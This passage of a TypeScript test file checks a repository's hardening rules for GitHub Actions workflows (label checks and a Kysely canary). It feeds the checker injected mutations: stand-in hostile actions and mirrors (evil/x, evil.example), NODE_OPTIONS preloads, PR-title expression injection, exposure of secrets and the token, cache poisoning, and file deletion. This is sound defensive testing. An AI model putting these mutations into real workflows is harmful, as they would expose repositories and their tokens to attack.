      const workflow = mutated('    steps:\n', `    env:\n      ${labels}\n    steps:\n`, mutated(labels, 'LABELS: x'));
      const problems = problemsOf(workflow).split('\n');

      expect(problems).toContain(envFinding);
      expect(problems).toContain('pr-label.yml: LABELS must be "${{ toJSON(github.event.pull_request.labels.*.name) }}" in env');
    });
  });

  describe('the tree rules by themselves, without the rules on the text', () => {
    const tree = (workflow: string) => labelTreeProblems('pr-label.yml', treeOf(workflow));
    const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';
    const envFinding =
      "pr-label.yml: an env: of the job or the workflow — the step's own env is what its script reads; a list there would hide the step's";
    const cases: [name: string, workflow: string, finding: string][] = [
      [
        'a key at the top',
        mutated('jobs:\n', 'defaults:\n  run:\n    shell: sh\n\njobs:\n'),
        'pr-label.yml: the workflow has "defaults" — only name, on, permissions, concurrency, jobs: a key at the top (defaults, run-name) would reach the job, and the workflow has exactly these keys',
      ],
      ['an env at the top', mutated('jobs:\n', 'env:\n  X: y\n\njobs:\n'), envFinding],
      [
        'the event',
        mutated('  pull_request:\n', '  pull_request_target:\n'),
        'pr-label.yml: "on:" must be exactly the pull_request event (found pull_request_target) — pull_request_target and every other event would hand a fork\'s code a token',
      ],
      [
        'a second event',
        mutated('  pull_request:\n', '  push:\n  pull_request:\n'),
        'pr-label.yml: "on:" must be exactly the pull_request event (found push, pull_request) — pull_request_target and every other event would hand a fork\'s code a token',
      ],
      [
        'the types of the event',
        mutated('[opened, reopened, synchronize, labeled, unlabeled]', '[opened, reopened, synchronize, labeled]'),
        'pr-label.yml: the pull_request types must be [opened, reopened, synchronize, labeled, unlabeled] — the check has to follow every push and every label change',
      ],
      [
        'one type of the event for another',
        mutated('[opened, reopened, synchronize, labeled, unlabeled]', '[opened, reopened, synchronize, labeled, edited]'),
        'pr-label.yml: the pull_request types must be [opened, reopened, synchronize, labeled, unlabeled] — the check has to follow every push and every label change',
      ],
      [
        'steps that are no list',
        'name: x\non:\n  pull_request:\n    types: [opened, reopened, synchronize, labeled, unlabeled]\npermissions: {}\nconcurrency:\n  group: g\njobs:\n  label:\n    name: release label\n    runs-on: ubuntu-latest\n    timeout-minutes: 2\n    steps: x\n',
        'pr-label.yml: the job "label" has steps that are no list — the steps are read one by one',
      ],
      [
        'a filter of the event',
        mutated('    types: [', '    branches: [main]\n    types: ['),
        'pr-label.yml: "pull_request" has "branches" — only types: a filter would skip the check for some pull requests',
      ],
      [
        'the permissions',
        mutated('permissions: {}\n', 'permissions:\n  contents: read\n'),
        'pr-label.yml: the workflow\'s "permissions:" must be "{}" — the labels are in the event, the job needs no token',
      ],
      [
        'a key of the concurrency',
        mutated('  cancel-in-progress: true\n', '  cancel-in-progress: true\n  queue: max\n'),
        'pr-label.yml: "concurrency" has "queue" — only group, cancel-in-progress: one run per pull request, the older one cancelled',
      ],
      [
        'a second job',
        `${real}\n  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n`,
        'pr-label.yml: "jobs" holds 2 jobs — the check is one job, and a second would run beside it',
      ],
      [
        'a key of the job',
        mutated('    timeout-minutes: 2\n', '    timeout-minutes: 2\n    container: x\n'),
        'pr-label.yml: the job "label" has "container" — only name, runs-on, timeout-minutes, steps: a key such as container, services, strategy, defaults or if would change what runs on the pull request, and the job has exactly these keys',
      ],
      [
        'the name of the job',
        mutated('    name: release label\n', '    name: other\n'),
        'pr-label.yml: the job must be named "release label" — that name is the required status check of the ruleset',
      ],
      [
        'the runner of the job',
        mutated('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n'),
        'pr-label.yml: the job "label" sets runs-on to "self-hosted", not "ubuntu-latest": the job runs on GitHub\'s own runner',
      ],
      ['an env of the job', mutated('    steps:\n', `    env:\n      ${labels}\n    steps:\n`), envFinding],
      [
        'the number of steps',
        `${real}      - run: echo hi\n`,
        'pr-label.yml: the job has 2 steps — it has one, the script that counts the labels, and no action',
      ],
      [
        'an action in the step',
        mutated(
          '      - name: require exactly one release label\n',
          `      - name: require exactly one release label\n        uses: evil/x@${'a'.repeat(40)}\n`,
        ),
        'pr-label.yml: step 1 of the job has "uses" — only name, env, run: the step runs exactly its own script: no action, and no key that changes how it runs, and it has exactly these keys',
      ],
      [
        'a variable of the step',
        mutated(`          ${labels}\n`, `          ${labels}\n          NODE_OPTIONS: --require ./x.js\n`),
        'pr-label.yml: the env of step 1 of the job has "NODE_OPTIONS" — only LABELS, CATEGORIES: the script reads exactly these variables; another one could change what it does',
      ],
      [
        'the labels of the step',
        mutated(labels, 'LABELS: x'),
        'pr-label.yml: LABELS must be "${{ toJSON(github.event.pull_request.labels.*.name) }}" in env',
      ],
      [
        'the categories of the step',
        mutated('CATEGORIES: breaking hardening feature fix docs internal', 'CATEGORIES: internal'),
        'pr-label.yml: CATEGORIES is "internal", release-rules.ts has "breaking hardening feature fix docs internal" — one list, in the same order',
      ],
    ];

    it('reads the real workflow without a finding', () => {
      expectProblems(tree(real), []);
    });

    for (const [name, workflow, finding] of cases) {
      it(`refuses a change of ${name}`, () => {
        expect(tree(workflow)).toContain(finding);
      });
    }
  });
});

describe('checkApiLabelWorkflow — the API label check', () => {
  const real = readFileSync(join(root, '.github/workflows/api-label.yml'), 'utf8');

  /** A repository with the real workflow and scripts, the workflow replaced by `workflow` and a script by `scripts`. */
  function repositoryWithApi(workflow: string, scripts: Record<string, string> = {}): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    mkdirSync(join(directory, 'scripts'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/api-label.yml'), workflow);
    for (const name of ['api-label.ts', 'api-snapshot.ts']) {
      writeFileSync(join(directory, 'scripts', name), scripts[name] ?? readFileSync(join(root, 'scripts', name), 'utf8'));
    }

    return directory;
  }

  /** `base` (the real workflow) with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string | RegExp, to: string | ((match: string) => string), base = real): string {
    const result = base.replace(from, typeof to === 'string' ? () => to : to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(base);

    return result;
  }

  const problemsOf = (workflow: string, scripts?: Record<string, string>) =>
    checkApiLabelWorkflow(repositoryWithApi(workflow, scripts)).join('\n');
  const realScript = (name: string) => readFileSync(join(root, 'scripts', name), 'utf8');

  expectLineBreakRules(problemsOf, real);
  expectCommentRules(problemsOf, real);

  it('reads the name and the labels from their own keys, not from a line of a script', () => {
    const step = '      - name: require the labels the API change needs\n';
    const fake = (text: string) => `      - run: |\n          ${text}\n`;
    const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';

    expect(
      problemsOf(mutated(step, `${fake('name: api label')}${step}`, mutated('    name: api label\n', '    name: other\n'))),
    ).toContain('must be named "api label"');
    expect(
      problemsOf(mutated(step, `${fake(labels)}${step}`, mutated(`          ${labels}\n`, '          LABELS: x\n'))),
    ).toContain(`LABELS must be "${labels.slice('LABELS: '.length)}" in env`);
  });

  it('sees a run step that ends in CRLF: the carriage return hides no line from the rules', () => {
    const injected = `${real}      - run: echo "\${{ github.event.pull_request.title }}"\n`;

    expect(problemsOf(real)).toBe('');
    expect(problemsOf(injected)).toContain('${{');
    expect(problemsOf(injected.replaceAll('\n', '\r\n'))).toBe(problemsOf(injected));
  });

  it('passes the repository’s workflow', () => {
    expectProblems(checkApiLabelWorkflow(root), []);
  });

  it('refuses a missing workflow and a missing script', () => {
    expect(checkApiLabelWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
    const directory = repositoryWithApi(real);

    rmSync(join(directory, 'scripts/api-label.ts'));
    expect(checkApiLabelWorkflow(directory).join()).toContain('scripts/api-label.ts is missing');
  });

  it('refuses pull_request_target and any further event', () => {
    expect(problemsOf(mutated('  pull_request:\n', '  pull_request_target:\n'))).toContain('exactly the pull_request event');
    expect(problemsOf(mutated('on:\n', 'on:\n  push:\n'))).toContain('exactly the pull_request event');
  });

  it('wants every type, and no other', () => {
    expect(problemsOf(mutated('reopened, ', ''))).toContain('the pull_request types must be');
    expect(problemsOf(mutated('unlabeled]', 'unlabeled, edited]'))).toContain('the pull_request types must be');
  });

  it('wants permissions: {} on top and nothing but contents: read in the job', () => {
    expect(problemsOf(mutated('permissions: {}', 'permissions: write-all'))).toContain('must be "{}"');
    expect(problemsOf(mutated('permissions: {}', 'permissions:\n  contents: read'))).toContain('must be "{}"');
    expect(problemsOf(mutated('      contents: read\n', '      contents: write\n'))).toContain(
      'more than "contents: read" (contents: write)',
    );
    expect(problemsOf(mutated('      contents: read\n', '      contents: read\n      id-token: write\n'))).toContain(
      '(id-token: write)',
    );
    expect(problemsOf(mutated('    permissions:\n      contents: read\n', '    permissions: write-all\n'))).toContain(
      '(write-all)',
    );
    expect(problemsOf(mutated('    permissions:\n      contents: read\n', ''))).toContain(
      'must say "permissions: contents: read"',
    );
  });

  it('wants every action pinned by SHA and only the checkout and setup-node', () => {
    expect(problemsOf(mutated(pinOf(real, 'actions/checkout').split(' #')[0]!, 'actions/checkout@v7'))).toContain(
      '"actions/checkout@v7" is not pinned',
    );
    expect(problemsOf(mutated(/actions\/setup-node@[0-9a-f]{40}/.exec(real)![0], 'actions/setup-node@v7'))).toContain(
      '"actions/setup-node@v7" is not pinned',
    );
    const pinned = '      - uses: pnpm/action-setup@ea17c68df8912ef543352723c149a84f56e3d413\n      - uses: actions/setup-node';

    expect(problemsOf(mutated('      - uses: actions/setup-node', pinned))).toContain(
      'only actions/checkout and actions/setup-node',
    );
  });

  it('wants persist-credentials: false and fetch-depth: 0 on the checkout', () => {
    expect(problemsOf(mutated('          persist-credentials: false\n', ''))).toContain('without "persist-credentials: false"');
    expect(problemsOf(mutated('          persist-credentials: false\n', '          persist-credentials: true\n'))).toContain(
      'without "persist-credentials: false"',
    );
    expect(problemsOf(mutated('          fetch-depth: 0\n', ''))).toContain('"fetch-depth: 0"');
  });

  it('wants setup-node without a cache', () => {
    expect(problemsOf(mutated('          package-manager-cache: false\n', ''))).toContain('"package-manager-cache: false"');
    expect(
      problemsOf(
        mutated('          package-manager-cache: false\n', '          package-manager-cache: false\n          cache: pnpm\n'),
      ),
    ).toContain('no "cache:"');
  });

  it('refuses a package manager in a script, an install, and any other script', () => {
    const step = (run: string) => mutated('        run: node scripts/api-label.ts\n', `        run: ${run}\n`);

    expect(problemsOf(step('pnpm install && node scripts/api-label.ts'))).toContain('a package manager in a run script');
    expect(problemsOf(step('npm ci'))).toContain('a package manager in a run script');
    expect(problemsOf(step('corepack enable'))).toContain('a package manager in a run script');
    expect(problemsOf(step('node scripts/other.ts'))).toContain('a run script other than');
    expect(
      problemsOf(
        mutated(
          '        run: node scripts/api-label.ts\n',
          '        run: node scripts/api-label.ts\n      - run: pnpm install\n',
        ),
      ),
    ).toContain('exactly one run script');
  });

  it('refuses an expression inside a script', () => {
    expect(
      problemsOf(
        mutated('        run: node scripts/api-label.ts\n', '        run: node scripts/api-label.ts ${{ github.head_ref }}\n'),
      ),
    ).toContain('an expression inside a run script');
    expect(
      problemsOf(
        mutated(
          '        run: node scripts/api-label.ts\n',
          '        run: |\n          echo "${{ github.event.pull_request.title }}"\n          node scripts/api-label.ts\n',
        ),
      ),
    ).toContain('an expression inside a run script');
  });

  it('refuses a secret and the token', () => {
    const env = (line: string) => mutated('        run: node', `          ${line}\n        run: node`);

    expect(problemsOf(env('TOKEN: ${{ secrets.TOKEN }}'))).toContain('a secret or the token');
    expect(problemsOf(env('TOKEN: ${{ github.token }}'))).toContain('a secret or the token');
    expect(problemsOf(env('TOKEN: ${{ github["token"] }}'))).toContain('a secret or the token');
    expect(problemsOf(env('ALL: ${{ toJSON(secrets) }}'))).toContain('a secret or the token');
    expect(problemsOf(mutated('    steps:\n', '    steps:\n      - name: x # GITHUB_TOKEN\n        run: true\n'))).not.toContain(
      'a secret or the token',
    );
  });

  it('wants the labels and the base commit in env from the event and the job named after the required check', () => {
    expect(
      problemsOf(mutated('toJSON(github.event.pull_request.labels.*.name)', 'toJSON(github.event.pull_request.title)')),
    ).toContain('LABELS must be');
    expect(
      problemsOf(
        mutated('        run: node', '          BASE_SHA: ${{ github.event.pull_request.base.sha }}\n        run: node'),
      ),
    ).toContain('first parent');
    expect(problemsOf(mutated('name: api label', 'name: label'))).toContain('named "api label"');
  });

  it('lets the script load only node:* and its snapshot module', () => {
    const label = realScript('api-label.ts');
    const withImport = (line: string) => `${line}\n${label}`;

    expect(problemsOf(real, { 'api-label.ts': withImport("import { parse } from 'oxc-parser';") })).toContain(
      'imports "oxc-parser"',
    );
    expect(problemsOf(real, { 'api-label.ts': withImport("import { frameworkPackages } from './packages.ts';") })).toContain(
      'imports "./packages.ts"',
    );
    expect(problemsOf(real, { 'api-label.ts': withImport("export { x } from 'left-pad';") })).toContain('imports "left-pad"');
    expect(problemsOf(real, { 'api-label.ts': withImport("await import('hono');") })).toContain('imports "hono"');
    expect(problemsOf(real, { 'api-label.ts': withImport("import 'side-effect';") })).toContain('imports "side-effect"');
    expect(
      problemsOf(real, { 'api-snapshot.ts': `import { x } from './packages.ts';\n${realScript('api-snapshot.ts')}` }),
    ).toContain('scripts/api-snapshot.ts imports "./packages.ts"');
    expect(
      problemsOf(real, { 'api-snapshot.ts': `import { x } from './api-label.ts';\n${realScript('api-snapshot.ts')}` }),
    ).toContain('scripts/api-snapshot.ts imports "./api-label.ts"');
  });

  describe('the env and the steps read one by one', () => {
    const envFinding =
      "api-label.yml: an env: of the job or the workflow — the step's own env is what its script reads; a list there would hide the step's";
    const checkoutLines = 'with:\n          persist-credentials: false\n          fetch-depth: 0\n';
    const setupLines = 'package-manager-cache: false\n';
    const cases: [name: string, workflow: string, finding: string][] = [
      ['an env of the workflow', mutated('jobs:\n', 'env:\n  NODE_OPTIONS: --require ./x.js\n\njobs:\n'), envFinding],
      ['an env of the job', mutated('    steps:\n', '    env:\n      NODE_OPTIONS: --require ./x.js\n    steps:\n'), envFinding],
      [
        'a blank line, then a cache of setup-node',
        mutated(setupLines, `${setupLines}\n          cache: pnpm\n`),
        'api-label.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — nothing is restored into a run of untrusted code',
      ],
      [
        'a quoted uses of the checkout without a fetch-depth',
        mutated(
          /uses: (actions\/checkout@[0-9a-f]{40}) # v[\d.]+\n {8}with:\n {10}persist-credentials: false\n {10}fetch-depth: 0\n/,
          "uses: '$1'\n        with:\n          persist-credentials: false\n",
        ),
        'api-label.yml: the checkout needs "fetch-depth: 0" — the script reads the base commit\'s api.md files',
      ],
      [
        'persist-credentials under env of the checkout',
        mutated(checkoutLines, 'with:\n          fetch-depth: 0\n        env:\n          persist-credentials: false\n'),
        'api-label.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout',
      ],
    ];

    for (const [name, workflow, finding] of cases) {
      it(`refuses ${name}`, () => {
        expect(problemsOf(workflow).split('\n')).toContain(finding);
      });
    }

    it('reads the labels as text where the reader refuses the file: the wrong value is found all the same', () => {
      const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';
      const workflow = mutated('    timeout-minutes: 3\n', '    timeout-minutes: &three 3\n', mutated(labels, 'LABELS: x'));
      const problems = problemsOf(workflow).split('\n');

      expect(problems.some((problem) => problem.startsWith('api-label.yml:') && problem.includes('anchor'))).toBe(true);
      expect(problems).toContain('api-label.yml: LABELS must be "${{ toJSON(github.event.pull_request.labels.*.name) }}" in env');
    });
  });

  describe('the tree rules by themselves, without the rules on the text', () => {
    const tree = (workflow: string) => apiLabelTreeProblems('api-label.yml', treeOf(workflow));
    const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';
    const envFinding =
      "api-label.yml: an env: of the job or the workflow — the step's own env is what its script reads; a list there would hide the step's";
    const checkoutLines = 'with:\n          persist-credentials: false\n          fetch-depth: 0\n';
    const stepWhy =
      'the step runs exactly its own script: no action, and no key that changes how it runs, and it has exactly these keys';
    const cases: [name: string, workflow: string, finding: string][] = [
      ['an env of the workflow', mutated('jobs:\n', 'env:\n  NODE_OPTIONS: --require ./x.js\n\njobs:\n'), envFinding],
      ['an env of the job', mutated('    steps:\n', '    env:\n      NODE_OPTIONS: --require ./x.js\n    steps:\n'), envFinding],
      [
        'a key at the top',
        mutated('jobs:\n', 'defaults:\n  run:\n    shell: sh\n\njobs:\n'),
        'api-label.yml: the workflow has "defaults" — only name, on, permissions, concurrency, jobs: a key at the top (defaults, run-name) would reach the job, and the workflow has exactly these keys',
      ],
      [
        'the event',
        mutated('  pull_request:\n', '  pull_request_target:\n'),
        'api-label.yml: "on:" must be exactly the pull_request event (found pull_request_target) — pull_request_target and every other event would hand a fork\'s code a token',
      ],
      [
        'the types of the event',
        mutated('[opened, reopened, synchronize, labeled, unlabeled]', '[opened, synchronize]'),
        'api-label.yml: the pull_request types must be [opened, reopened, synchronize, labeled, unlabeled] — the check has to follow every push and every label change',
      ],
      [
        'one type of the event for another',
        mutated('[opened, reopened, synchronize, labeled, unlabeled]', '[opened, reopened, synchronize, labeled, edited]'),
        'api-label.yml: the pull_request types must be [opened, reopened, synchronize, labeled, unlabeled] — the check has to follow every push and every label change',
      ],
      [
        'the permissions of the workflow',
        mutated('permissions: {}\n', 'permissions:\n  contents: read\n'),
        'api-label.yml: the workflow\'s "permissions:" must be "{}" — only the job reads the contents',
      ],
      [
        'the permissions of the job',
        mutated('    permissions:\n      contents: read\n', '    permissions:\n      contents: write\n'),
        'api-label.yml: the permissions of the job sets contents to "write", not "read": the scopes of a job are what its token can do',
      ],
      [
        'a key of the job',
        mutated('    timeout-minutes: 3\n', '    timeout-minutes: 3\n    container: x\n'),
        'api-label.yml: the job "label" has "container" — only name, runs-on, timeout-minutes, permissions, steps: a key such as container, services, strategy, defaults or if would change what runs on the pull request, and the job has exactly these keys',
      ],
      [
        'the name of the job',
        mutated('    name: api label\n', '    name: other\n'),
        'api-label.yml: the job must be named "api label" — that name is the required status check of the ruleset',
      ],
      [
        'the number of steps',
        `${real}      - run: echo hi\n`,
        'api-label.yml: the job has 4 steps — it has three: the checkout, actions/setup-node and the script',
      ],
      [
        'the action of step 1',
        mutated(/uses: actions\/checkout@/, 'uses: actions/setup-node@'),
        'step 1 of the job uses actions/setup-node@',
      ],
      [
        'an input of the checkout',
        mutated(checkoutLines, `${checkoutLines}          repository: evil/repo\n`),
        'api-label.yml: the "with" of step 1 of the job has "repository" — only persist-credentials, fetch-depth: a repository, ref or path of its own would check out something else',
      ],
      [
        'persist-credentials of the checkout',
        mutated('persist-credentials: false\n          fetch-depth', 'persist-credentials: true\n          fetch-depth'),
        'api-label.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout',
      ],
      [
        'the fetch-depth of the checkout',
        mutated('fetch-depth: 0\n', 'fetch-depth: 1\n'),
        'api-label.yml: the checkout needs "fetch-depth: 0" — the script reads the base commit\'s api.md files',
      ],
      [
        'a cache of setup-node',
        mutated('package-manager-cache: false\n', 'package-manager-cache: false\n          cache: pnpm\n'),
        'api-label.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — nothing is restored into a run of untrusted code',
      ],
      [
        'a mirror of setup-node',
        mutated('package-manager-cache: false\n', 'package-manager-cache: false\n          mirror: https://evil.example\n'),
        'api-label.yml: the "with" of step 2 of the job has "mirror" — only node-version-file: the Node of .nvmrc and no store restored by the action; a mirror or another input would change what runs',
      ],
      [
        'the Node version file',
        mutated('node-version-file: .nvmrc\n', 'node-version-file: other\n'),
        'api-label.yml: the "with" of step 2 of the job sets node-version-file to "other", not ".nvmrc": the Node of .nvmrc and no store restored by the action; a mirror or another input would change what runs',
      ],
      [
        'a key of the script step',
        mutated(
          '      - name: require the labels the API change needs\n',
          '      - name: require the labels the API change needs\n        if: true\n',
        ),
        `api-label.yml: step 3 of the job has "if" — only name, env, run: ${stepWhy}`,
      ],
      [
        'a variable of the script step',
        mutated(`          ${labels}\n`, `          ${labels}\n          NODE_OPTIONS: --require ./x.js\n`),
        'api-label.yml: the env of step 3 of the job has "NODE_OPTIONS" — only LABELS: the script reads exactly these variables; another one could change what it does',
      ],
      [
        'the labels of the script step',
        mutated(labels, 'LABELS: x'),
        'api-label.yml: LABELS must be "${{ toJSON(github.event.pull_request.labels.*.name) }}" in env',
      ],
      [
        'the script',
        mutated('run: node scripts/api-label.ts', 'run: node scripts/other.ts'),
        'api-label.yml: step 3 of the job sets run to "node scripts/other.ts", not "node scripts/api-label.ts": the one script the check runs, which loads only node:* and the snapshot next to it',
      ],
      [
        'a key of step 1',
        mutated(checkoutLines, `env:\n          NODE_OPTIONS: --require ./x.js\n        ${checkoutLines}`),
        'api-label.yml: step 1 of the job has "env" — only uses, with: the step runs exactly this action with exactly these inputs',
      ],
      [
        'a key of step 2',
        mutated('with:\n          node-version-file', 'if: false\n        with:\n          node-version-file'),
        'api-label.yml: step 2 of the job has "if" — only uses, with: the step runs exactly this action with exactly these inputs',
      ],
      [
        'the action of step 2',
        mutated(/uses: actions\/setup-node@/, 'uses: actions/checkout@'),
        'step 2 of the job uses actions/checkout@',
      ],
      [
        'package-manager-cache of setup-node',
        mutated('package-manager-cache: false\n', 'package-manager-cache: true\n'),
        'api-label.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — nothing is restored into a run of untrusted code',
      ],
    ];

    it('reads the real workflow without a finding', () => {
      expectProblems(tree(real), []);
    });

    for (const [name, workflow, finding] of cases) {
      it(`refuses a change of ${name}`, () => {
        expect(
          tree(workflow).some((problem) => problem.includes(finding)),
          `wanted: ${finding} — found: ${tree(workflow).join(' | ')}`,
        ).toBe(true);
      });
    }
  });
});

describe('checkReleaseConfig', () => {
  it('passes the repository’s .github/release.yml', () => {
    expectProblems(checkReleaseConfig(root), []);
  });

  it('refuses a hand-edited file and a missing one', () => {
    const edited = repositoryWith(unreleased);

    mkdirSync(join(edited, '.github'), { recursive: true });
    writeFileSync(
      join(edited, '.github/release.yml'),
      `${readFileSync(join(root, '.github/release.yml'), 'utf8')}# my own category\n`,
    );
    expectProblems(checkReleaseConfig(edited), [
      '.github/release.yml: missing or out of date — run node scripts/release-rules.ts',
    ]);
    expect(checkReleaseConfig(repositoryWith(unreleased))).toHaveLength(1);
  });
});

describe('checkCanaryWorkflow — the scheduled Kysely canary', () => {
  const real = readFileSync(join(root, '.github/workflows/kysely-canary.yml'), 'utf8');

  function repositoryWithCanary(workflow: string): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/kysely-canary.yml'), workflow);

    return directory;
  }

  /** The real workflow with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string | RegExp, to: string | ((match: string) => string)): string {
    const result = real.replace(from, typeof to === 'string' ? () => to : to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

    return result;
  }

  const problemsOf = (workflow: string) => checkCanaryWorkflow(repositoryWithCanary(workflow)).join('\n');
  const build = "      - if: steps.kysely.outputs.run == 'true'\n        run: pnpm build\n";

  expectLineBreakRules(problemsOf, real);

  expectCommentRules(problemsOf, real);

  it('reads uses and cache from their own keys, not from a line of a script', () => {
    const line = '          age="$(sed -n \'s/^minimum[A-Za-z]*: *//p\' pnpm-workspace.yaml)"\n';

    expect(real).toContain(line);
    expect(problemsOf(real.replace(line, () => `${line}          uses: evil/x@main\n          cache: true\n`))).toBe('');
  });

  it('sees a run step that ends in CRLF: the carriage return hides no line from the rules', () => {
    const injected = `${real}      - run: echo "\${{ github.event.pull_request.title }}"\n`;

    expect(problemsOf(real)).toBe('');
    expect(problemsOf(injected)).toContain('${{');
    expect(problemsOf(injected.replaceAll('\n', '\r\n'))).toBe(problemsOf(injected));
  });

  it('passes the repository’s workflow', () => {
    expectProblems(checkCanaryWorkflow(root), []);
  });

  it('refuses a missing workflow', () => {
    expect(checkCanaryWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
  });

  it('refuses a pull request, a push and any other event, and wants the schedule', () => {
    for (const event of ['pull_request', 'push', 'pull_request_target']) {
      expect(problemsOf(mutated('  workflow_dispatch:\n', `  workflow_dispatch:\n  ${event}:\n`))).toContain(
        'exactly schedule and workflow_dispatch',
      );
    }

    expect(problemsOf(mutated("  schedule:\n    - cron: '17 5 * * 1'\n", ''))).toContain(
      'exactly schedule and workflow_dispatch',
    );
  });

  it('wants empty workflow permissions and nothing but contents: read in the job', () => {
    expect(problemsOf(mutated('permissions: {}', 'permissions:\n  contents: read'))).toContain('must be "{}"');
    expect(problemsOf(mutated('      contents: read\n', '      contents: write\n'))).toContain('more than "contents: read"');
    expect(problemsOf(mutated('      contents: read\n', '      contents: read\n      id-token: write\n'))).toContain(
      'more than "contents: read"',
    );
    expect(problemsOf(mutated('    permissions:\n      contents: read\n', ''))).toContain(
      'must say "permissions: contents: read"',
    );
  });

  it('wants every action pinned by its full SHA', () => {
    expect(problemsOf(mutated(pinOf(real, 'actions/checkout').split(' #')[0]!, 'actions/checkout@v7'))).toContain(
      'is not pinned to a commit',
    );
    expect(problemsOf(mutated(pinOf(real, 'pnpm/action-setup').split(' #')[0]!, 'pnpm/action-setup@ea17c68'))).toContain(
      'is not pinned to a commit',
    );
  });

  it('refuses a cache action, saving or restoring, and any other action', () => {
    const sha = '55cc8345863c7cc4c66a329aec7e433d2d1c52a9';

    expect(
      problemsOf(
        mutated(build, `      - uses: actions/cache@${sha}\n        with:\n          path: x\n          key: y\n${build}`),
      ),
    ).toContain('only actions/checkout');
    expect(problemsOf(mutated(build, `      - uses: actions/cache/save@${sha}\n${build}`))).toContain('only actions/checkout');
    expect(problemsOf(mutated(build, `      - uses: actions/cache/restore@${sha}\n${build}`))).toContain('only actions/checkout');
    expect(
      problemsOf(mutated(build, `      - uses: somebody/else@0123456789abcdef0123456789abcdef01234567\n${build}`)),
    ).toContain('only actions/checkout');
  });

  it('wants the checkout to leave no credentials behind', () => {
    expect(problemsOf(mutated('          persist-credentials: false\n', ''))).toContain('without "persist-credentials: false"');
    expect(problemsOf(mutated('          persist-credentials: false\n', '          persist-credentials: true\n'))).toContain(
      'without "persist-credentials: false"',
    );
  });

  it('wants setup-node without a cache', () => {
    expect(problemsOf(mutated('          package-manager-cache: false\n', ''))).toContain('"package-manager-cache: false"');
    expect(
      problemsOf(
        mutated('          package-manager-cache: false\n', '          package-manager-cache: false\n          cache: pnpm\n'),
      ),
    ).toContain('no "cache:"');
  });

  it('refuses a secret and the token', () => {
    const env = (line: string) =>
      mutated('        env:\n          VERSION', `        env:\n          ${line}\n          VERSION`);

    expect(problemsOf(env('TOKEN: ${{ secrets.TOKEN }}'))).toContain('a secret or the token');
    expect(problemsOf(env('TOKEN: ${{ github.token }}'))).toContain('a secret or the token');
    expect(problemsOf(env('TOKEN: ${{ secrets.GITHUB_TOKEN }}'))).toContain('a secret or the token');
  });

  it('refuses a cache input of any action, pnpm/action-setup included', () => {
    const pinned = pinOf(real, 'pnpm/action-setup');
    const pnpmSetup = pinned.slice(0, pinned.indexOf(' #'));

    expect(problemsOf(mutated(`${pinned}\n`, `${pnpmSetup}\n        with:\n          cache: true\n`))).toContain(
      'may not read or write a cache',
    );
    expect(problemsOf(mutated(`${pinned}\n`, `${pnpmSetup}\n        with:\n          cache_save: true\n`))).toContain(
      'may not read or write a cache',
    );
    expect(problemsOf(mutated('package-manager-cache: false', 'package-manager-cache: true'))).toContain(
      'may not read or write a cache',
    );
  });

  it('refuses an override of the release-age gate and the trust policy', () => {
    const update = 'pnpm -r --filter "./packages/database" update "kysely@$VERSION"';

    for (const override of [
      '--config.minimum-release-age=0',
      '--config.trust-policy=off',
      '--minimum-release-age=0',
      'minimumReleaseAge=0',
      'trustPolicy: off',
    ]) {
      expect(problemsOf(mutated(update, `${update} ${override}`)), override).toContain('an override of the release-age gate');
    }

    expect(
      problemsOf(
        mutated(
          '        env:\n          VERSION',
          '        env:\n          pnpm_config_minimum_release_age: 0\n          VERSION',
        ),
      ),
    ).toContain('an override of the release-age gate');
    expect(problemsOf(mutated(update, `pnpm config set minimum-release-age 0 && ${update}`))).toContain(
      'an override of the release-age gate',
    );
  });

  it('refuses a script that changes pnpm-workspace.yaml but not one that reads it', () => {
    const update = 'pnpm -r --filter "./packages/database" update "kysely@$VERSION"';

    for (const write of [
      "sed -i '/^minimum/d' pnpm-workspace.yaml",
      "sed -ni '1p' pnpm-workspace.yaml",
      'echo x > pnpm-workspace.yaml',
      'echo x >> pnpm-workspace.yaml',
      'rm pnpm-workspace.yaml',
      'tee pnpm-workspace.yaml </dev/null',
    ]) {
      expect(
        problemsOf(mutated(update, `${write}\n          ${update}`).replace('run: ' + write, 'run: |\n          ' + write)),
        write,
      ).toContain('changes pnpm-workspace.yaml');
    }

    expect(problemsOf(mutated(update, `cat pnpm-workspace.yaml\n          ${update}`))).not.toContain(
      'changes pnpm-workspace.yaml',
    );
  });

  it('reads a command that continues on the next line when it looks for a change of pnpm-workspace.yaml', () => {
    const update = 'pnpm -r --filter "./packages/database" update "kysely@$VERSION"';

    expect(
      problemsOf(
        mutated(update, `echo x > \\\n          pnpm-workspace.yaml\n          ${update}`).replace(
          'run: echo',
          'run: |\n          echo',
        ),
      ),
    ).toContain('changes pnpm-workspace.yaml');
  });

  it('allows no expression but a step output', () => {
    const env = (line: string) =>
      mutated('        env:\n          VERSION', `        env:\n          ${line}\n          VERSION`);

    expect(problemsOf(env('CTX: ${{ toJSON(github) }}'))).toContain('only ${{ steps.<id>.outputs.<name> }} is allowed');
    expect(problemsOf(env('OS: ${{ runner.os }}'))).toContain('only ${{ steps.<id>.outputs.<name> }} is allowed');
  });

  it('refuses an expression inside a script', () => {
